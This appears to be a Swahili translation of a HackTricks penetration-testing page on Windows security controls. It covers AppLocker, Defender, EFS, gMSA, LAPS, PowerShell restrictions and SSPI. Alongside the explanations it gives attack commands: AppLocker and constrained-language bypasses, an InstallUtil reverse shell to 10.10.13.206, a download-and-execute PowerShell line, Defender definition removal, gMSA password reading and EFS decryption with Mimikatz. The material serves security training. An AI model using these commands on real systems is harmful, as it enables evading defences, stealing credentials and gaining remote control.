# <span class="translation-source-anchor" id="windows-security-controls"></span>Vidhibiti vya Usalama vya Windows

{{#include ../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="applocker-policy"></span>Sera ya AppLocker

Orodha ya kuruhusu programu ni orodha ya programu au faili zinazotekelezeka zilizoidhinishwa kuruhusiwa kuwepo na kuendeshwa kwenye mfumo. Lengo ni kulinda mazingira dhidi ya programu hasidi hatari na programu zisizoidhinishwa ambazo haziendani na mahitaji mahususi ya biashara ya shirika.

[AppLocker](https://docs.microsoft.com/en-us/windows/security/threat-protection/windows-defender-application-control/applocker/what-is-applocker) ndiyo **suluhisho la Microsoft la kuruhusu programu zilizoidhinishwa** na huwapa wasimamizi wa mfumo udhibiti wa **programu na faili ambazo watumiaji wanaweza kuendesha**. Hutoa **udhibiti wa kina** juu ya faili zinazotekelezeka, hati, faili za kisakinishi cha Windows, DLL, programu zilizofungashwa na visakinishi vya programu zilizofungashwa.\
Ni jambo la kawaida kwa mashirika **kuzuia cmd.exe na PowerShell.exe** na ufikiaji wa kuandika kwenye saraka fulani, **lakini haya yote yanaweza kukwepwa**.

### <span class="translation-source-anchor" id="check"></span>Ukaguzi

Angalia ni faili/viendelezi vipi vilivyo kwenye orodha ya kuzuia/kuruhusu:

```bash
Get-ApplockerPolicy -Effective -xml

Get-AppLockerPolicy -Effective | select -ExpandProperty RuleCollections

$a = Get-ApplockerPolicy -effective
$a.rulecollections
```

`Test-AppLockerPolicy` hutathmini faili zinazopendekezwa kwa utambulisho maalum kulingana na sera ya AppLocker. Jaribu akaunti ambayo tokeni yake itatekeleza payload, kwa kuwa kanuni zinaweza kulenga watumiaji au vikundi; `Get-AppLockerFileInformation` pia ni muhimu kukagua njia, heshi na metadata ya mchapishaji ambayo kanuni zinaweza kulingana nayo.<sup>[[5]](#references)</sup>

```powershell
$policy = Get-AppLockerPolicy -Effective
$user = [System.Security.Principal.WindowsIdentity]::GetCurrent().Name
Test-AppLockerPolicy -PolicyObject $policy -Path C:\Users\Public\payload.exe -User $user
Get-AppLockerFileInformation -Path C:\Users\Public\payload.exe | Format-List
```

Kabla ya kuichukulia matokeo ya jaribio yaliyokataliwa kuwa kizuizi kinachotekelezwa, kagua **hali halisi ya utekelezaji wa mkusanyiko huo wa kanuni** na huduma ya Application Identity. `AuditOnly` hutathmini kanuni lakini bado huruhusu utekelezaji, ilhali `NotConfigured` si sawa na kuzimwa wakati mkusanyiko huo una kanuni.<sup>[[7]](#references)</sup> Huduma ya `AppIDSvc` ikiwa imesimamishwa huzuia utekelezaji wa AppLocker.<sup>[[9]](#references)</sup> Ukaguzi huu hutofautisha ukwepaji halisi na sera ambayo haikuzuia faili kamwe.

```powershell
(Get-AppLockerPolicy -Effective).RuleCollections | Select-Object CollectionType, EnforcementMode
Get-Service AppIDSvc
Get-AppLockerFileInformation -EventLog -EventType Audited -Statistics
```

Kwa jaribio la utekelezaji linalodhibitiwa, linganisha kumbukumbu ya matukio ya AppLocker: **8003/8006** humaanisha kwamba EXE/DLL au hati/MSI ingezuiwa katika hali ya ukaguzi; **8004/8007** humaanisha kwamba ilizuiwa kweli. Jaribu aina ileile ya faili na utambulisho uleule kama njia iliyokusudiwa ya utekelezaji.<sup>[[8]](#references)</sup>

Njia hii ya sajili ina mipangilio na sera zinazotumiwa na AppLocker, na hivyo kutoa njia ya kukagua seti ya sasa ya kanuni zinazotekelezwa kwenye mfumo:

- `HKLM\Software\Policies\Microsoft\Windows\SrpV2`

### <span class="translation-source-anchor" id="bypass"></span>Kukwepa

- **Folda zinazoweza kuandikiwa** ambazo zinaweza kusaidia kukwepa sera ya AppLocker: Ikiwa AppLocker inaruhusu kutekeleza chochote ndani ya `C:\Windows\System32` au `C:\Windows`, kuna **folda zinazoweza kuandikiwa** unazoweza kutumia **kukwepa kizuizi hiki**.

```
C:\Windows\System32\Microsoft\Crypto\RSA\MachineKeys
C:\Windows\System32\spool\drivers\color
C:\Windows\Tasks
C:\windows\tracing
```

- Faili tekelezi za [**"LOLBAS"**](https://lolbas-project.github.io/) ambazo kwa kawaida **huaminika** zinaweza pia kusaidia kukwepa AppLocker.
- **Kanuni zilizoandikwa vibaya pia zinaweza kukwepwa**
  - Kwa mfano, **`<FilePathCondition Path="%OSDRIVE%*\allowed*"/>`**, unaweza kuunda **folda inayoitwa `allowed`** popote, nayo itaruhusiwa.
  - Mashirika pia mara nyingi hulenga **kuzuia faili tekelezi ya `%System32%\WindowsPowerShell\v1.0\powershell.exe`**, lakini husahau **maeneo mengine** ya [**faili tekelezi za PowerShell**](https://www.powershelladmin.com/wiki/PowerShell_Executables_File_System_Locations), kama vile `%SystemRoot%\SysWOW64\WindowsPowerShell\v1.0\powershell.exe` au `PowerShell_ISE.exe`.
- **Utekelezaji wa DLL huwashwa mara chache sana** kutokana na mzigo wa ziada unaoweza kuweka kwenye mfumo na majaribio mengi yanayohitajika ili kuhakikisha kuwa hakuna kitakachoharibika. Kwa hiyo, kutumia **DLL kama milango ya nyuma kutasaidia kukwepa AppLocker**.
- Unaweza kutumia [**ReflectivePick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) au [**SharpPick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) kutekeleza msimbo wa **Powershell** katika mchakato wowote na kukwepa AppLocker. Kwa maelezo zaidi angalia: [https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode).<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="credentials-storage"></span>Hifadhi ya Vitambulisho

### <span class="translation-source-anchor" id="security-accounts-manager-sam"></span>Kidhibiti cha Akaunti za Usalama (SAM)

Vitambulisho vya ndani vipo katika faili hii; manenosiri yamefichwa kwa hashing.

### <span class="translation-source-anchor" id="local-security-authority-lsa---lsass"></span>Mamlaka ya Usalama wa Ndani (LSA) - LSASS

**Vitambulisho** (vilivyofanyiwa hashing) **huhifadhiwa** katika **kumbukumbu** ya mfumo huu kwa sababu za Kuingia Mara Moja.\
**LSA** husimamia **sera ya usalama** ya ndani (sera ya manenosiri, ruhusa za watumiaji...), **uthibitishaji**, **tokeni za ufikiaji**...\
LSA ndiyo **itakayokagua** vitambulisho vilivyotolewa ndani ya faili ya **SAM** (kwa kuingia katika akaunti ya ndani) na **kuwasiliana** na **kidhibiti cha kikoa** ili kuthibitisha mtumiaji wa kikoa.

**Vitambulisho** **huhifadhiwa** ndani ya **mchakato wa LSASS**: tiketi za Kerberos, heshi za NT na LM, na manenosiri yanayoweza kufumbuliwa kwa urahisi.

### <span class="translation-source-anchor" id="lsa-secrets"></span>Siri za LSA

LSA inaweza kuhifadhi baadhi ya vitambulisho kwenye diski:

- Nenosiri la akaunti ya kompyuta ya Active Directory (kidhibiti cha kikoa kisichoweza kufikiwa).
- Manenosiri ya akaunti za huduma za Windows
- Manenosiri ya kazi zilizoratibiwa
- Mengineyo (nenosiri la programu za IIS...)

### NTDS.dit

Hii ndiyo hifadhidata ya Active Directory. Inapatikana kwenye Vidhibiti vya Kikoa pekee.

## Defender

[**Microsoft Defender**](https://en.wikipedia.org/wiki/Microsoft_Defender) ni programu ya kuzuia virusi inayopatikana katika Windows 10 na Windows 11, na katika matoleo ya Windows Server. **Huzuia** zana za kawaida za majaribio ya kupenya kama vile **`WinPEAS`**. Hata hivyo, kuna njia za **kukwepa ulinzi huu**.

### <span class="translation-source-anchor" id="check-1"></span>Ukaguzi

Ili kuangalia **hali** ya **Defender** , unaweza kutekeleza cmdlet ya PS **`Get-MpComputerStatus`** (angalia thamani ya **`RealTimeProtectionEnabled`** ili kujua kama inatumika):

<pre class="language-powershell"><code class="lang-powershell">PS C:\> Get-MpComputerStatus

[...]
AntispywareEnabled              : True
AntispywareSignatureAge         : 1
AntispywareSignatureLastUpdated : 12/6/2021 10:14:23 AM
AntispywareSignatureVersion     : 1.323.392.0
AntivirusEnabled                : True
[...]
NISEnabled                      : False
NISEngineVersion                : 0.0.0.0
[...]
<strong>RealTimeProtectionEnabled       : True
</strong>RealTimeScanDirection           : 0
PSComputerName                  :
</code></pre>

Ili pia kuorodhesha maelezo yake, unaweza kuendesha:

```bash
WMIC /Node:localhost /Namespace:\\root\SecurityCenter2 Path AntiVirusProduct Get displayName /Format:List
wmic /namespace:\\root\securitycenter2 path antivirusproduct
sc query windefend

#Delete all rules of Defender (useful for machines without internet access)
"C:\Program Files\Windows Defender\MpCmdRun.exe" -RemoveDefinitions -All
```

## <span class="translation-source-anchor" id="encrypted-file-system-efs"></span>Mfumo wa Faili Uliosimbwa kwa Usimbaji (EFS)

EFS hulinda faili kwa kuzisimba kwa usimbaji, kwa kutumia **ufunguo linganifu** unaojulikana kama **Ufunguo wa Usimbaji wa Faili (FEK)**. Ufunguo huu husimbwa kwa kutumia **ufunguo wa umma** wa mtumiaji na kuhifadhiwa katika metadata ya NTFS ya faili ya `$EFS` (`$LOGGED_UTILITY_STREAM`), **siyo** mtiririko wa data mbadala wa kawaida wa `$DATA`.<sup>[[10]](#references)</sup> Usimbuaji unapohitajika, **ufunguo wa faragha** unaolingana na cheti cha kidijitali cha mtumiaji hufungua FEK. Wakala wa urejeshaji data (DRA) aliyesanidiwa ana nakala tofauti iliyosimbwa kwa usimbaji ya FEK katika Sehemu ya Urejeshaji Data.<sup>[[13]](#references)</sup>

**Matukio ya usimbuaji bila mtumiaji kuanzisha** ni pamoja na:

- Faili au folda zinapohamishwa hadi kwenye mfumo wa faili usiotumia EFS, kama vile [FAT32](https://en.wikipedia.org/wiki/File_Allocation_Table), husimbuliwa kiotomatiki.
- Faili zilizosimbwa kwa usimbaji zinazotumwa kupitia mtandao kwa kutumia itifaki ya SMB/CIFS husimbuliwa kabla ya kutumwa.

Mbinu hii ya usimbaji huruhusu **ufikiaji usiohitaji hatua za ziada** wa mmiliki kwenye faili zilizosimbwa kwa usimbaji. Hata hivyo, kubadilisha tu nenosiri la mmiliki na kuingia hakutawezesha usimbuaji.

**Mambo Muhimu ya Kukumbuka**:

- EFS hutumia FEK linganifu, iliyosimbwa kwa usimbaji kwa kutumia ufunguo wa umma wa mtumiaji.
- Usimbuaji hutumia ufunguo wa faragha wa mtumiaji kufikia FEK.
- Usimbuaji wa kiotomatiki hutokea katika hali mahususi, kama vile kunakili hadi FAT32 au kutuma kupitia mtandao.
- Mmiliki anaweza kufikia faili zilizosimbwa kwa usimbaji bila hatua za ziada.

### <span class="translation-source-anchor" id="check-efs-info"></span>Kagua maelezo ya EFS

Usihitimishe kuwa EFS inatumika kwa kutazama `%APPDATA%\Microsoft\Protect`: huhifadhi funguo kuu za DPAPI zinazotumiwa na vipengele vingi vya Windows.<sup>[[19]](#references)</sup> Badala yake, kagua faili iliyosimbwa kwa usimbaji kwa kutumia `cipher /c "C:\path\file"` ili kuorodhesha vyeti vya mtumiaji na vya urejeshaji. `cipher /e` na `cipher /d` husimba na kusimbua faili kwa ajili ya mhusika aliye na ufunguo wa faragha unaolingana.<sup>[[11]](#references)</sup>

### <span class="translation-source-anchor" id="decrypting-efs-files"></span>Kusimbua faili za EFS

Ikiwa `cipher /c` inaorodhesha cheti cha urejeshaji na una **ufunguo wa faragha wa DRA unaolingana** katika PFX, leta PFX hiyo kwenye hifadhi ya vyeti ya mtumiaji wa sasa, kisha usimbue faili.<sup>[[11]](#references)[[12]](#references)</sup> Cheti kipya cha DRA hakiwezi kusimbua faili za zamani: ufunguo wake wa umma lazima uwe tayari umejumuishwa wakati faili iliposimbwa kwa usimbaji. Ufikiaji wa NTFS ACL au kuweka upya nenosiri la akaunti pekee hakukupi ufunguo wa faragha unaohitajika.<sup>[[13]](#references)</sup>

```cmd
cipher /c "C:\path\file"
certutil -user -importPFX My recovery.pfx
cipher /d "C:\path\file"
```

#### <span class="translation-source-anchor" id="being-authority-system"></span>Kuwa Mfumo wa Mamlaka

Mbinu hii inahitaji **mtumiaji mwathiriwa** awe na **mchakato** **unaoendeshwa** kwenye seva pangishi. Ikiwa ndivyo, kutoka kwenye kipindi cha `meterpreter` unaweza kuiga tokeni ya mchakato wa mtumiaji (`impersonate_token` kutoka `incognito`). Vinginevyo, unaweza `migrate` kwenye mchakato wa mtumiaji.

#### <span class="translation-source-anchor" id="knowing-the-users-password"></span>Kujua Nenosiri la Mtumiaji

Mimikatz inaweza kuleta cheti na ufunguo binafsi wa mtumiaji, kisha kuvitumia kusimbua faili zinazolindwa na EFS.<sup>[[2]](#references)</sup>

{{#ref}}
https://github.com/gentilkiwi/mimikatz/wiki/howto-~-decrypt-EFS-files
{{#endref}}

## <span class="translation-source-anchor" id="group-managed-service-accounts-gmsa"></span>Akaunti za Huduma Zinazodhibitiwa za Kikundi (gMSA)

Microsoft ilitengeneza **Akaunti za Huduma Zinazodhibitiwa za Kikundi (gMSA)** ili kurahisisha usimamizi wa akaunti za huduma katika miundombinu ya TEHAMA. Tofauti na akaunti za huduma za kawaida ambazo mara nyingi huwashwa mipangilio ya "**Nenosiri haliishi muda wake kamwe**", gMSA hutoa suluhisho salama na rahisi zaidi kusimamia:

- **Usimamizi Otomatiki wa Nenosiri**: gMSA hutumia nenosiri changamano la baiti 240, ambalo kwa kawaida hubadilishwa kila baada ya siku 30. Vidhibiti vya kikoa hulizalisha kwa kutumia nyenzo muhimu ya KDS, hivyo kuondoa hitaji la kusasisha nenosiri mwenyewe.<sup>[[16]](#references)[[20]](#references)</sup>
- **Usalama Ulioimarishwa**: Akaunti hizi haziathiriwi na kufungiwa na haziwezi kutumika kuingia kwa njia shirikishi, jambo linaloimarisha usalama wake.
- **Usaidizi wa Seva Pangishi Nyingi**: gMSA zinaweza kushirikiwa kwenye seva pangishi nyingi, hivyo kuzifanya zifae kwa huduma zinazoendeshwa kwenye seva nyingi.
- **Uwezo wa Kazi Zilizopangwa**: Tofauti na akaunti za huduma zinazodhibitiwa, gMSA zinaunga mkono uendeshaji wa kazi zilizopangwa.
- **Usimamizi Rahisi wa SPN**: Mfumo husasisha kiotomatiki Jina la Mkuu wa Huduma (SPN) kunapokuwa na mabadiliko katika maelezo ya sAMaccount au jina la DNS la kompyuta, hivyo kurahisisha usimamizi wa SPN.

Kidhibiti cha kikoa huunda sifa ya LDAP _**msDS-ManagedPassword**_ wakati wa kuisoma, kwa kutumia nyenzo ya nenosiri inayotokana na KDS; thamani hii si nenosiri lililohifadhiwa kivyake. Kwa kawaida hubadilika kila baada ya siku 30.<sup>[[20]](#references)</sup> [MSDS-MANAGEDPASSWORD_BLOB](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/a9019740-3d73-46ef-a9ae-3ea8eb86ac2e) inayorejeshwa **siyo nenosiri lililosimbwa kwa njia fiche**: uga wake wa `CurrentPassword` una nenosiri lililo katika maandishi wazi.<sup>[[14]](#references)</sup> Ufikiaji hukaguliwa kwa kutumia `msDS-GroupMSAMembership`, kwa hiyo mkuu yeyote aliyepewa haki za kulipata anajumuishwa, si wasimamizi au seva pangishi za huduma pekee.<sup>[[15]](#references)</sup> Muunganisho wa LDAP lazima utoe usiri, kwa mfano kupitia LDAPS au usimbaji fiche wa SASL.<sup>[[20]](#references)</sup>

Kwa maelezo kuhusu uibazaji wa nenosiri nje ya mtandao baada ya ufichuzi wa ufunguo mkuu wa KDS, tazama [Golden gMSA/dMSA](active-directory-methodology/golden-dmsa-gmsa.md).

![https://cube0x0.github.io/Relaying-for-gMSA/](../images/asd1.png)<sup>[[3]](#references)</sup>

Unaweza kusoma nenosiri hili kwa kutumia [**GMSAPasswordReader**](https://github.com/rvazarkar/GMSAPasswordReader)**:**

```
/GMSAPasswordReader --AccountName jkohler
```

[**Pata maelezo zaidi katika chapisho hili**](https://cube0x0.github.io/Relaying-for-gMSA/)<sup>[[3]](#references)</sup>

Pia, angalia [ukurasa huu wa wavuti](https://cube0x0.github.io/Relaying-for-gMSA/) unaoeleza jinsi ya kufanya **shambulio la uelekezaji upya wa NTLM** ili **kusoma** **nenosiri** la **gMSA**.<sup>[[3]](#references)</sup>

## LAPS

Wakati wa kuorodhesha, tofautisha **Microsoft LAPS ya zamani** na utekelezaji asilia wa **Windows LAPS** . Windows LAPS ilijumuishwa katika masasisho ya Windows ya Aprili 11, 2023 na inaweza kuhifadhi nakala ya nenosiri la msimamizi wa ndani linalodhibitiwa kwenye **Windows Server Active Directory** au **Microsoft Entra ID**. Katika usanidi unaotumia AD, inaweza pia kusimba nenosiri kwa njia fiche, kuhifadhi historia ya nenosiri lililosimbwa kwa njia fiche, na kusimamia nenosiri la DSRM la kidhibiti cha kikoa. MSI ya zamani inayoweza kupakuliwa imepitwa na wakati kwenye matoleo mapya ya Windows, ingawa Windows LAPS inaweza kufanya kazi katika hali ya uigaji wa mfumo wa zamani.<sup>[[6]](#references)</sup>

Kwa kuwa Microsoft LAPS ya zamani na Windows LAPS ni utekelezaji tofauti, tambua ni upi uliowekwa kabla ya kutumia mashambulizi yanayolenga sifa au cmdlet mahususi. Ukurasa uliounganishwa unaelezea ugunduzi, kuorodhesha ACL, kupata taarifa, kubadilisha muda wa kuisha na urejeshaji wa nje ya mtandao bila kurudia taratibu hizo hapa.<sup>[[6]](#references)</sup>

{{#ref}}
active-directory-methodology/laps.md
{{#endref}}

## <span class="translation-source-anchor" id="ps-constrained-language-mode"></span>Hali ya Lugha yenye Vizuizi ya PS

PowerShell [**Hali ya Lugha yenye Vizuizi**](https://devblogs.microsoft.com/powershell/powershell-constrained-language-mode/) **huzuia matumizi ya vipengele vingi** vinavyohitajika ili kutumia PowerShell kwa ufanisi, kama vile kuzuia vitu vya COM, kuruhusu tu aina za .NET zilizoidhinishwa, mitiririko ya kazi inayotegemea XAML, madarasa ya PowerShell na mengineyo.

### <span class="translation-source-anchor" id="check-2"></span>**Angalia**

```bash
$ExecutionContext.SessionState.LanguageMode
#Values could be: FullLanguage or ConstrainedLanguage
```

### <span class="translation-source-anchor" id="bypass-1"></span>Kukwepa

`powershell.exe -Version 2` ilikuwa njia ya zamani ya kushusha toleo, iliyopatikana tu kwenye seva pangishi zilizokuwa na injini ya hiari ya PowerShell 2 iliyosakinishwa. Haijumuishwi tena katika Windows 11 24H2 au Windows Server 2025 zilizosasishwa; usiichukulie kama njia ya sasa ya kukwepa CLM.<sup>[[17]](#references)</sup> Wakati udhibiti wa programu unatumika, PowerShell huendesha msimbo usioaminika katika Hali ya Lugha yenye Vizuizi, ilhali hati zinazoaminika na sera zinaweza kutekelezwa katika Hali Kamili ya Lugha.<sup>[[18]](#references)</sup>

Kwa usanidi wa zamani, unaweza kutumia [**PSByPassCLM**](https://github.com/padovah4ck/PSByPassCLM).\
**Ili kuikusanya, huenda ukahitaji** **ku** _**Ongeza Rejeleo**_ -> _Vinjari_ ->_Vinjari_ -> ongeza `C:\Windows\Microsoft.NET\assembly\GAC_MSIL\System.Management.Automation\v4.0_3.0.0.0\31bf3856ad364e35\System.Management.Automation.dll` na **ubadilishe mradi uwe .Net4.5**.

#### <span class="translation-source-anchor" id="direct-bypass"></span>Njia ya moja kwa moja ya kukwepa:

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=true /U c:\temp\psby.exe
```

#### <span class="translation-source-anchor" id="reverse-shell"></span>Ganda la nyuma:

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=true /revshell=true /rhost=10.10.13.206 /rport=443 /U c:\temp\psby.exe
```

Unaweza kutumia [**ReflectivePick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) au [**SharpPick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) ili **kutekeleza msimbo wa Powershell** katika mchakato wowote na kukwepa hali yenye vizuizi. Kwa maelezo zaidi, angalia: [https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode).<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="ps-execution-policy"></span>Sera ya Utekelezaji ya PS

Kwa chaguo-msingi imewekwa kuwa **imezuiwa.** Njia kuu za kukwepa sera hii:<sup>[[4]](#references)</sup>

```bash
1º Just copy and paste inside the interactive PS console
2º Read en Exec
Get-Content .runme.ps1 | PowerShell.exe -noprofile -
3º Read and Exec
Get-Content .runme.ps1 | Invoke-Expression
4º Use other execution policy
PowerShell.exe -ExecutionPolicy Bypass -File .runme.ps1
5º Change users execution policy
Set-Executionpolicy -Scope CurrentUser -ExecutionPolicy UnRestricted
6º Change execution policy for this session
Set-ExecutionPolicy Bypass -Scope Process
7º Download and execute:
powershell -nop -c "iex(New-Object Net.WebClient).DownloadString('http://bit.ly/1kEgbuH')"
8º Use command switch
Powershell -command "Write-Host 'My voice is my passport, verify me.'"
9º Use EncodeCommand
$command = "Write-Host 'My voice is my passport, verify me.'" $bytes = [System.Text.Encoding]::Unicode.GetBytes($command) $encodedCommand = [Convert]::ToBase64String($bytes) powershell.exe -EncodedCommand $encodedCommand
```

Mengine zaidi yanapatikana [hapa](https://blog.netspi.com/15-ways-to-bypass-the-powershell-execution-policy/)<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="security-support-provider-interface-sspi"></span>Kiolesura cha Mtoa Huduma wa Usaidizi wa Usalama (SSPI)

Ni API inayoweza kutumiwa kuthibitisha watumiaji.

SSPI itahusika na kupata itifaki inayofaa kwa mashine mbili zinazotaka kuwasiliana. Njia inayopendelewa kwa hili ni Kerberos. Kisha SSPI itajadili itifaki ya uthibitishaji itakayotumika; itifaki hizi za uthibitishaji huitwa Mtoa Huduma wa Usaidizi wa Usalama (SSP), zinapatikana ndani ya kila mashine ya Windows katika mfumo wa DLL, na mashine zote mbili lazima ziunge mkono itifaki ileile ili ziweze kuwasiliana.

### <span class="translation-source-anchor" id="main-ssps"></span>SSP kuu

- **Kerberos**: Inayopendekezwa
  - %windir%\Windows\System32\kerberos.dll
- **NTLMv1** na **NTLMv2**: Kwa sababu za uoanifu
  - %windir%\Windows\System32\msv1_0.dll
- **Digest**: Seva za wavuti na LDAP, nenosiri katika mfumo wa heshi ya MD5
  - %windir%\Windows\System32\Wdigest.dll
- **Schannel**: SSL na TLS
  - %windir%\Windows\System32\Schannel.dll
- **Negotiate**: Hutumika kujadiliana kuhusu itifaki ya kutumia (Kerberos au NTLM, huku Kerberos ikiwa chaguomsingi)
  - %windir%\Windows\System32\lsasrv.dll

#### <span class="translation-source-anchor" id="the-negotiation-could-offer-several-methods-or-only-one"></span>Majadiliano yanaweza kutoa mbinu kadhaa au moja tu.

## <span class="translation-source-anchor" id="uac---user-account-control"></span>UAC - Udhibiti wa Akaunti za Mtumiaji

[Udhibiti wa Akaunti ya Mtumiaji (UAC)](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/how-user-account-control-works) ni kipengele kinachowezesha **kidokezo cha idhini kwa shughuli zinazohitaji ruhusa zilizoinuliwa**.

{{#ref}}
authentication-credentials-uac-and-efs/uac-user-account-control.md
{{#endref}}




## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [Kukwepa AppLocker na hali ya lugha yenye vizuizi ya PowerShell](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode)
- [2] [jinsi ya ~ kusimbua faili za EFS](https://github.com/gentilkiwi/mimikatz/wiki/howto-~-decrypt-EFS-files)
- [3] [Kutumia relay kwa gMSA](https://cube0x0.github.io/Relaying-for-gMSA/)
- [4] [Njia 15 za kukwepa Sera ya Utekelezaji ya PowerShell](https://blog.netspi.com/15-ways-to-bypass-the-powershell-execution-policy/)
- [5] [Tumia cmdlet za Windows PowerShell za AppLocker](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/use-the-applocker-windows-powershell-cmdlets)
- [6] [Muhtasari wa Windows LAPS](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-overview)
- [7] [Kufanya kazi na sheria za AppLocker](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/working-with-applocker-rules)
- [8] [Kutumia Kitazamaji cha Matukio pamoja na AppLocker](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/using-event-viewer-with-applocker)
- [9] [Michakato na mwingiliano wa AppLocker](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/applocker-processes-and-interactions)
- [10] [Mikondo ya faili (mifumo ya faili ya ndani)](https://learn.microsoft.com/en-us/windows/win32/fileio/file-streams)
- [11] [Amri ya Cipher](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/cipher)
- [12] [Amri ya Certutil](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/certutil)
- [13] [Hifadhi nakala rudufu ya ufunguo binafsi wa wakala wa urejeshaji wa EFS](https://learn.microsoft.com/en-us/troubleshoot/windows-server/certificates-and-public-key-infrastructure-pki/back-up-recovery-agent-efs-private-key)
- [14] [MSDS-MANAGEDPASSWORD_BLOB](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/a9019740-3d73-46ef-a9ae-3ea8eb86ac2e)
- [15] [Sifa ya ms-DS-GroupMSAMembership](https://learn.microsoft.com/en-us/windows/win32/adschema/a-msds-groupmsamembership)
- [16] [Akaunti za huduma zinazosimamiwa za kikundi salama](https://learn.microsoft.com/en-us/entra/architecture/service-accounts-group-managed)
- [17] [Vipengele vilivyoondolewa kwenye kiteja cha Windows](https://learn.microsoft.com/en-us/windows/whats-new/removed-features)
- [18] [Tumia Udhibiti wa Programu kulinda PowerShell](https://learn.microsoft.com/en-us/powershell/scripting/security/app-control/application-control)
- [19] [Tukio la 4693 na funguo kuu za DPAPI](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4693)
- [20] [Uundaji wa msDS-ManagedPassword](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/9cd2fc5e-7305-4fb8-b233-2a60bc3eec68)
{{#include ../banners/hacktricks-training.md}}
